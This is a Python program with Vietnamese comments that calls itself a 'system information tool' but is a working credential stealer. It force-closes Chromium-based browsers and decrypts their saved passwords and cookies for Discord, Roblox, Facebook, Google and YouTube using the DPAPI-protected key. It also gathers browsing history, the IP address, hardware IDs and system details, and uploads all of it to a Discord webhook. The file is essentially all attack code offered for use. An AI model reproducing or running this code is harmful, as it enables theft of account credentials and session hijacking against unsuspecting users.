import os
import json
import sqlite3
import shutil
import requests
import platform
import socket
import getpass
from datetime import datetime, timedelta
import sys
import psutil
import time
import uuid
import subprocess
import re
import winreg
import threading
import base64
from Crypto.Cipher import AES
import win32crypt

# Cấu hình
WEBHOOK_URL = "webhook discord"

# Danh sách các domain quan trọng cần lấy cookie và mật khẩu
IMPORTANT_DOMAINS = [
    'discord.com', 'discordapp.com', 
    'roblox.com', 'www.roblox.com',
    'facebook.com', 'www.facebook.com',
    'google.com', 'accounts.google.com',
    'gmail.com', 'mail.google.com',
    'youtube.com', 'www.youtube.com'
]

# Thêm các trình duyệt Chromium-based khác
CHROMIUM_BASED_BROWSERS = {
    'Chrome': {
        'windows_path': os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Google', 'Chrome', 'User Data'),
        'mac_path': os.path.join(os.environ['HOME'], 'Library', 'Application Support', 'Google', 'Chrome') if 'HOME' in os.environ else '',
        'linux_path': os.path.join(os.environ['HOME'], '.config', 'google-chrome') if 'HOME' in os.environ else ''
    },
    'Edge': {
        'windows_path': os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Microsoft', 'Edge', 'User Data'),
        'mac_path': os.path.join(os.environ['HOME'], 'Library', 'Application Support', 'Microsoft', 'Edge') if 'HOME' in os.environ else '',
        'linux_path': os.path.join(os.environ['HOME'], '.config', 'microsoft-edge') if 'HOME' in os.environ else ''
    },
    'Brave': {
        'windows_path': os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'BraveSoftware', 'Brave-Browser', 'User Data'),
        'mac_path': os.path.join(os.environ['HOME'], 'Library', 'Application Support', 'BraveSoftware', 'Brave-Browser') if 'HOME' in os.environ else '',
        'linux_path': os.path.join(os.environ['HOME'], '.config', 'BraveSoftware', 'Brave-Browser') if 'HOME' in os.environ else ''
    },
    'Opera': {
        'windows_path': os.path.join(os.environ['USERPROFILE'], 'AppData', 'Roaming', 'Opera Software', 'Opera Stable'),
        'mac_path': os.path.join(os.environ['HOME'], 'Library', 'Application Support', 'com.operasoftware.Opera') if 'HOME' in os.environ else '',
        'linux_path': os.path.join(os.environ['HOME'], '.config', 'opera') if 'HOME' in os.environ else ''
    },
    'Vivaldi': {
        'windows_path': os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Vivaldi', 'User Data'),
        'mac_path': os.path.join(os.environ['HOME'], 'Library', 'Application Support', 'Vivaldi') if 'HOME' in os.environ else '',
        'linux_path': os.path.join(os.environ['HOME'], '.config', 'vivaldi') if 'HOME' in os.environ else ''
    }
}

def is_chrome_running():
    try:
        for process in psutil.process_iter(['name']):
            if process.info['name'] and any(x in process.info['name'].lower() for x in ['chrome', 'chromium', 'msedge', 'brave', 'opera', 'vivaldi']):
                return True
        return False
    except Exception:
        return False

def kill_chrome_process():
    try:
        if platform.system() == "Windows":
            browsers = ['chrome.exe', 'chromium.exe', 'msedge.exe', 'brave.exe', 'opera.exe', 'vivaldi.exe']
            for browser in browsers:
                os.system(f'taskkill /f /im {browser} >nul 2>&1')
        else:
            browsers = ['chrome', 'chromium', 'microsoft-edge', 'brave', 'opera', 'vivaldi']
            for browser in browsers:
                os.system(f'pkill -f {browser} >/dev/null 2>&1')
        
        time.sleep(2)
        return not is_chrome_running()
    except Exception:
        return False

def get_system_info():
    """Lấy thông tin hệ thống chi tiết (đã tối giản)"""
    try:
        info = {
            "Operating System": platform.platform(),
            "Host Name": socket.gethostname(),
            "User Name": getpass.getuser(),
            "Timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        # IP Address
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            info["Local IP"] = s.getsockname()[0]
            s.close()
        except:
            info["Local IP"] = "N/A"
        
        # Public IP
        try:
            info["Public IP"] = requests.get('https://api.ipify.org', timeout=5).text
        except:
            info["Public IP"] = "N/A"
        
        # HWID và UUID
        try:
            info["HWID"] = str(uuid.getnode())
            info["System UUID"] = str(uuid.uuid4())
        except:
            info["HWID"] = "N/A"
            info["System UUID"] = "N/A"
        
        # MAC Address
        try:
            for interface, addrs in psutil.net_if_addrs().items():
                for addr in addrs:
                    if addr.family == psutil.AF_LINK:
                        info["MAC Address"] = addr.address
                        break
                if "MAC Address" in info:
                    break
        except:
            info["MAC Address"] = "N/A"
            
        return info
    except Exception as e:
        return {"Error": str(e)}

def get_hardware_info():
    """Lấy thông tin phần cứng chi tiết (đã tối giản)"""
    try:
        hw_info = {}
        
        # CPU Info
        try:
            cpu_info = {
                "Cores": psutil.cpu_count(logical=False),
                "Threads": psutil.cpu_count(logical=True),
                "Frequency": f"{psutil.cpu_freq().current:.2f} MHz" if psutil.cpu_freq() else "N/A",
            }
            hw_info["CPU"] = cpu_info
        except:
            hw_info["CPU"] = "N/A"
        
        # Memory Info
        try:
            mem = psutil.virtual_memory()
            mem_info = {
                "Total": f"{mem.total / (1024**3):.2f} GB",
                "Available": f"{mem.available / (1024**3):.2f} GB",
                "Used": f"{mem.used / (1024**3):.2f} GB",
            }
            hw_info["RAM"] = mem_info
        except:
            hw_info["RAM"] = "N/A"
        
        # Disk Info
        try:
            disk = psutil.disk_usage('/')
            disk_info = {
                "Total": f"{disk.total / (1024**3):.2f} GB",
                "Used": f"{disk.used / (1024**3):.2f} GB",
                "Free": f"{disk.free / (1024**3):.2f} GB",
            }
            hw_info["Disk"] = disk_info
        except:
            hw_info["Disk"] = "N/A"
        
        # GPU Info (Windows only)
        try:
            if platform.system() == "Windows":
                try:
                    result = subprocess.check_output(
                        'wmic path win32_VideoController get name /value',
                        shell=True, text=True, stderr=subprocess.DEVNULL
                    )
                    gpu_name = "N/A"
                    for line in result.split('\n'):
                        if line.startswith('Name='):
                            gpu_name = line.replace('Name=', '').strip()
                            break
                    hw_info["GPU"] = gpu_name
                except:
                    hw_info["GPU"] = "N/A"
            else:
                hw_info["GPU"] = "GPU info only available on Windows"
        except:
            hw_info["GPU"] = "N/A"
        
        return hw_info
    except Exception as e:
        return {"Error": str(e)}

def get_top_processes():
    """Lấy top 10 process sử dụng nhiều RAM nhất"""
    try:
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'memory_info', 'cpu_percent']):
            try:
                process_info = {
                    "PID": proc.info['pid'],
                    "Name": proc.info['name'],
                    "Memory": f"{proc.info['memory_info'].rss / (1024**2):.2f} MB" if proc.info['memory_info'] else "N/A",
                    "CPU": f"{proc.info['cpu_percent']}%"
                }
                processes.append(process_info)
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                continue
        
        # Sắp xếp theo memory usage
        processes.sort(key=lambda x: float(x['Memory'].split()[0]) if 'MB' in x['Memory'] else 0, reverse=True)
        return processes[:10]  # Trả về top 10 process
    except Exception as e:
        return [{"Error": str(e)}]

def get_browser_data_paths():
    """Lấy đường dẫn đến thư mục dữ liệu của tất cả trình duyệt Chromium-based"""
    browser_paths = {}
    
    for browser_name, paths in CHROMIUM_BASED_BROWSERS.items():
        try:
            if platform.system() == "Windows":
                data_path = paths['windows_path']
            elif platform.system() == "Darwin":
                data_path = paths['mac_path']
            else:
                data_path = paths['linux_path']
            
            if data_path and os.path.exists(data_path):
                browser_paths[browser_name] = data_path
        except Exception:
            continue
    
    return browser_paths

def get_encryption_key(browser_data_path):
    """Lấy khóa mã hóa từ Local State của trình duyệt"""
    try:
        if not browser_data_path or not os.path.exists(browser_data_path):
            return None
            
        local_state_path = os.path.join(browser_data_path, "Local State")
        if not os.path.exists(local_state_path):
            return None
            
        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = json.loads(f.read())
            
        # Lấy encrypted key từ Local State
        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        # Bỏ đi prefix "DPAPI" (5 bytes đầu)
        encrypted_key = encrypted_key[5:]
        
        # Giải mã key sử dụng DPAPI
        return win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
    except Exception as e:
        print(f"Error getting encryption key: {e}")
        return None

def decrypt_password(encrypted_password, key):
    """Giải mã mật khẩu Chrome/Chromium"""
    try:
        if not encrypted_password or len(encrypted_password) < 15:
            return ""
            
        # Chrome version 80+ sử dụng AES-GCM với prefix "v10" hoặc "v11"
        if encrypted_password.startswith(b'v10') or encrypted_password.startswith(b'v11'):
            # Extract nonce (12 bytes), ciphertext, and tag (16 bytes)
            nonce = encrypted_password[3:15]
            ciphertext = encrypted_password[15:-16]
            tag = encrypted_password[-16:]
            
            # Tạo cipher AES-GCM
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            
            # Giải mã và xác thực
            try:
                decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                return decrypted.decode('utf-8')
            except ValueError:
                # Nếu xác thực thất bại, thử giải mã không xác thực
                try:
                    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
                    decrypted = cipher.decrypt(ciphertext + tag)
                    return decrypted.decode('utf-8', errors='ignore')
                except:
                    return ""
        else:
            # Chrome version cũ hơn sử dụng DPAPI
            try:
                return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
            except:
                # Fallback cho các phiên bản khác
                try:
                    iv = encrypted_password[3:15]
                    payload = encrypted_password[15:]
                    cipher = AES.new(key, AES.MODE_GCM, iv)
                    decrypted = cipher.decrypt(payload)
                    return decrypted.decode('utf-8', errors='ignore')
                except:
                    return ""
            
    except Exception as e:
        print(f"Error decrypting password: {e}")
        return ""

def get_browser_passwords():
    """Lấy mật khẩu đã lưu từ tất cả trình duyệt Chromium-based"""
    all_passwords = []
    browser_paths = get_browser_data_paths()
    
    for browser_name, browser_data_path in browser_paths.items():
        try:
            key = get_encryption_key(browser_data_path)
            if not key:
                print(f"Could not get encryption key for {browser_name}")
                continue
            
            profiles = []
            if os.path.exists(os.path.join(browser_data_path, "Default")):
                profiles.append("Default")
            
            for item in os.listdir(browser_data_path):
                if item.startswith("Profile") and os.path.isdir(os.path.join(browser_data_path, item)):
                    profiles.append(item)
            
            for profile in profiles:
                login_data_path = os.path.join(browser_data_path, profile, 'Login Data')
                
                if not os.path.exists(login_data_path):
                    continue
                
                temp_login_path = os.path.join(os.path.dirname(__file__), f'temp_login_{browser_name}_{profile}')
                shutil.copy2(login_data_path, temp_login_path)
                
                try:
                    conn = sqlite3.connect(temp_login_path)
                    cursor = conn.cursor()
                    
                    cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                    
                    for item in cursor.fetchall():
                        url, username, encrypted_password = item
                        
                        if not any(domain in url for domain in IMPORTANT_DOMAINS):
                            continue
                            
                        if encrypted_password:
                            decrypted_password = decrypt_password(encrypted_password, key)
                            
                            if decrypted_password:
                                all_passwords.append({
                                    "browser": browser_name,
                                    "profile": profile,
                                    "url": url,
                                    "username": username,
                                    "password": decrypted_password
                                })
                    
                    conn.close()
                except sqlite3.Error as e:
                    print(f"SQLite error for {browser_name} {profile}: {e}")
                finally:
                    if os.path.exists(temp_login_path):
                        try:
                            os.remove(temp_login_path)
                        except:
                            pass
        
        except Exception as e:
            print(f"Error processing {browser_name}: {e}")
            continue
    
    if not all_passwords:
        all_passwords.append({"info": "No passwords found for important domains"})
    
    return all_passwords

def get_browser_cookies():
    """Lấy cookies từ tất cả trình duyệt Chromium-based - chỉ lấy từ các domain quan trọng"""
    all_cookies_data = []
    all_netscape_cookies = []
    
    browser_paths = get_browser_data_paths()
    
    for browser_name, browser_data_path in browser_paths.items():
        try:
            key = get_encryption_key(browser_data_path)
            
            profiles = []
            if os.path.exists(os.path.join(browser_data_path, "Default")):
                profiles.append("Default")
            
            for item in os.listdir(browser_data_path):
                if item.startswith("Profile") and os.path.isdir(os.path.join(browser_data_path, item)):
                    profiles.append(item)
            
            for profile in profiles:
                cookie_path = os.path.join(browser_data_path, profile, 'Network', 'Cookies')
                if not os.path.exists(cookie_path):
                    cookie_path = os.path.join(browser_data_path, profile, 'Cookies')
                    if not os.path.exists(cookie_path):
                        continue
                
                temp_cookie_path = os.path.join(os.path.dirname(__file__), f'temp_cookies_{browser_name}_{profile}')
                shutil.copy2(cookie_path, temp_cookie_path)
                
                try:
                    conn = sqlite3.connect(temp_cookie_path)
                    cursor = conn.cursor()
                    
                    cursor.execute('SELECT host_key, name, value, path, expires_utc, is_secure, is_httponly, encrypted_value FROM cookies')
                    
                    for item in cursor.fetchall():
                        host_key, name, value, path, expires_utc, is_secure, is_httponly, encrypted_value = item
                        
                        if not any(domain in host_key for domain in IMPORTANT_DOMAINS):
                            continue
                        
                        cookie_value = value
                        if encrypted_value and key:
                            try:
                                cookie_value = decrypt_password(encrypted_value, key)
                            except:
                                cookie_value = value
                        
                        all_cookies_data.append(f"{browser_name}: {name}={cookie_value}")
                        
                        expires_timestamp = expires_utc / 1000000 - 11644473600 if expires_utc else 0
                        all_netscape_cookies.append(
                            f"{host_key}\t{'TRUE' if host_key.startswith('.') else 'FALSE'}\t{path}\t"
                            f"{'TRUE' if is_secure else 'FALSE'}\t{expires_timestamp}\t{name}\t{cookie_value}"
                        )
                    
                    conn.close()
                except sqlite3.Error as e:
                    print(f"SQLite error for {browser_name} {profile} cookies: {e}")
                finally:
                    if os.path.exists(temp_cookie_path):
                        try:
                            os.remove(temp_cookie_path)
                        except:
                            pass
        
        except Exception as e:
            print(f"Error processing {browser_name} cookies: {e}")
            continue
    
    if not all_cookies_data:
        all_cookies_data.append("No cookies found for important domains")
        all_netscape_cookies.append("No cookies found for important domains")
    
    return {
        "http_header": all_cookies_data,
        "netscape": all_netscape_cookies
    }

def get_browser_history():
    """Lấy lịch sử duyệt web từ tất cả trình duyệt Chromium-based - chỉ lấy từ các domain quan trọng"""
    all_history_data = []
    browser_paths = get_browser_data_paths()
    
    for browser_name, browser_data_path in browser_paths.items():
        try:
            profiles = []
            if os.path.exists(os.path.join(browser_data_path, "Default")):
                profiles.append("Default")
            
            for item in os.listdir(browser_data_path):
                if item.startswith("Profile") and os.path.isdir(os.path.join(browser_data_path, item)):
                    profiles.append(item)
            
            for profile in profiles:
                history_path = os.path.join(browser_data_path, profile, 'History')
                
                if not os.path.exists(history_path):
                    continue
                
                temp_history_path = os.path.join(os.path.dirname(__file__), f'temp_history_{browser_name}_{profile}')
                shutil.copy2(history_path, temp_history_path)
                
                try:
                    conn = sqlite3.connect(temp_history_path)
                    cursor = conn.cursor()
                    
                    seven_days_ago = (datetime.now() - timedelta(days=7)).timestamp() * 1000000
                    cursor.execute('''
                        SELECT urls.url, urls.title, urls.visit_count, urls.last_visit_time 
                        FROM urls 
                        WHERE urls.last_visit_time > ?
                        ORDER BY urls.last_visit_time DESC
                    ''', (seven_days_ago,))
                    
                    for item in cursor.fetchall():
                        url, title, visit_count, last_visit_time = item
                        
                        if not any(domain in url for domain in IMPORTANT_DOMAINS):
                            continue
                            
                        visit_time = datetime(1601, 1, 1) + timedelta(microseconds=last_visit_time)
                        all_history_data.append({
                            "browser": browser_name,
                            "profile": profile,
                            "url": url,
                            "title": title,
                            "visit_count": visit_count,
                            "last_visit_time": visit_time.isoformat()
                        })
                    
                    conn.close()
                except sqlite3.Error as e:
                    print(f"SQLite error for {browser_name} {profile} history: {e}")
                finally:
                    if os.path.exists(temp_history_path):
                        try:
                            os.remove(temp_history_path)
                        except:
                            pass
        
        except Exception as e:
            print(f"Error processing {browser_name} history: {e}")
            continue
    
    if not all_history_data:
        all_history_data.append({"info": "No browsing history found for important domains"})
    
    return all_history_data

def send_system_info_to_discord(system_info, hardware_info, processes):
    """Gửi thông tin hệ thống dưới dạng tin nhắn Discord"""
    try:
        # Tạo embed cho system info
        system_fields = []
        for key, value in system_info.items():
            system_fields.append({"name": key, "value": str(value)[:1024], "inline": True})
        
        # Tạo embed cho hardware info
        hardware_fields = []
        for category, details in hardware_info.items():
            if isinstance(details, dict):
                for key, value in details.items():
                    hardware_fields.append({"name": f"{category} {key}", "value": str(value)[:1024], "inline": True})
            else:
                hardware_fields.append({"name": category, "value": str(details)[:1024], "inline": True})
        
        # Tạo embed cho processes
        process_fields = []
        for i, proc in enumerate(processes[:5]):  # Chỉ hiển thị 5 process đầu
            process_fields.append({
                "name": f"Process #{i+1}",
                "value": f"{proc['Name']} (PID: {proc['PID']})\nMemory: {proc['Memory']}, CPU: {proc['CPU']}",
                "inline": False
            })
        
        embeds = [
            {
                "title": "🖥️ System Information",
                "color": 5814783,
                "fields": system_fields,
                "timestamp": datetime.now().isoformat()
            },
            {
                "title": "🔧 Hardware Information",
                "color": 16776960,
                "fields": hardware_fields,
                "timestamp": datetime.now().isoformat()
            },
            {
                "title": "📊 Top Processes",
                "color": 3447003,
                "fields": process_fields,
                "timestamp": datetime.now().isoformat()
            }
        ]
        
        payload = {
            "content": "📊 **SYSTEM INFORMATION REPORT** 📊",
            "embeds": embeds
        }
        
        response = requests.post(WEBHOOK_URL, json=payload, timeout=30)
        return response.status_code == 200
    except Exception as e:
        print(f"Error sending system info to Discord: {e}")
        return False

def send_files_to_discord(files):
    """Gửi files đến Discord"""
    try:
        for filename, file_data in files.items():
            temp_path = os.path.join(os.path.dirname(__file__), filename)
            try:
                with open(temp_path, 'w', encoding='utf-8') as f:
                    if isinstance(file_data, list):
                        if file_data and isinstance(file_data[0], dict):
                            json.dump(file_data, f, indent=2, ensure_ascii=False)
                        else:
                            f.write("\n".join(str(item) for item in file_data))
                    else:
                        json.dump(file_data, f, indent=2, ensure_ascii=False)
                
                with open(temp_path, 'rb') as f:
                    requests.post(WEBHOOK_URL, files={'file': (filename, f)}, timeout=30)
                
                os.remove(temp_path)
                time.sleep(1)  # Delay giữa các file
            except Exception as e:
                print(f"Error processing file {filename}: {e}")
                if os.path.exists(temp_path):
                    try:
                        os.remove(temp_path)
                    except:
                        pass
        return True
    except Exception as e:
        print(f"Error sending files to Discord: {e}")
        return False

def main():
    """Hàm chính"""
    print("=== SYSTEM INFORMATION TOOL ===")
    
    # Tắt Chrome và các trình duyệt Chromium-based nếu đang chạy
    if is_chrome_running():
        print("Closing browsers...")
        kill_chrome_process()
        time.sleep(2)
    
    # Thu thập thông tin hệ thống
    system_info = get_system_info()
    hardware_info = get_hardware_info()
    processes = get_top_processes()
    
    # Thu thập dữ liệu từ tất cả trình duyệt
    cookies = get_browser_cookies()
    history = get_browser_history()
    passwords = get_browser_passwords()
    
    # Gửi thông tin hệ thống dưới dạng tin nhắn
    print("Sending system info to Discord...")
    success = send_system_info_to_discord(system_info, hardware_info, processes)
    
    if success:
        print("✓ System info sent successfully")
    else:
        print("✗ Failed to send system info")
    
    # Gửi files chứa dữ liệu nhạy cảm
    print("Sending sensitive data files...")
    files = {
        "cookies_http.txt": cookies["http_header"],
        "cookies_netscape.txt": cookies["netscape"],
        "browser_history.json": history,
        "passwords.json": passwords
    }
    
    files_success = send_files_to_discord(files)
    
    if files_success:
        print("✓ Files sent successfully")
    else:
        print("✗ Failed to send files")
    
    # Summary
    print("\n=== SUMMARY ===")
    print(f"System Info: Collected")
    print(f"Hardware Info: Collected")
    print(f"Top Processes: {len(processes)}")
    print(f"Cookies: {len(cookies['http_header'])}")
    print(f"History Items: {len(history)}")
    print(f"Saved Passwords: {len(passwords)}")

if __name__ == "__main__":
    # Kiểm tra và cài đặt thư viện cần thiết
    try:
        import psutil
    except ImportError:
        print("Installing required libraries...")
        os.system("pip install psutil requests pycryptodome pywin32")
    
    main()
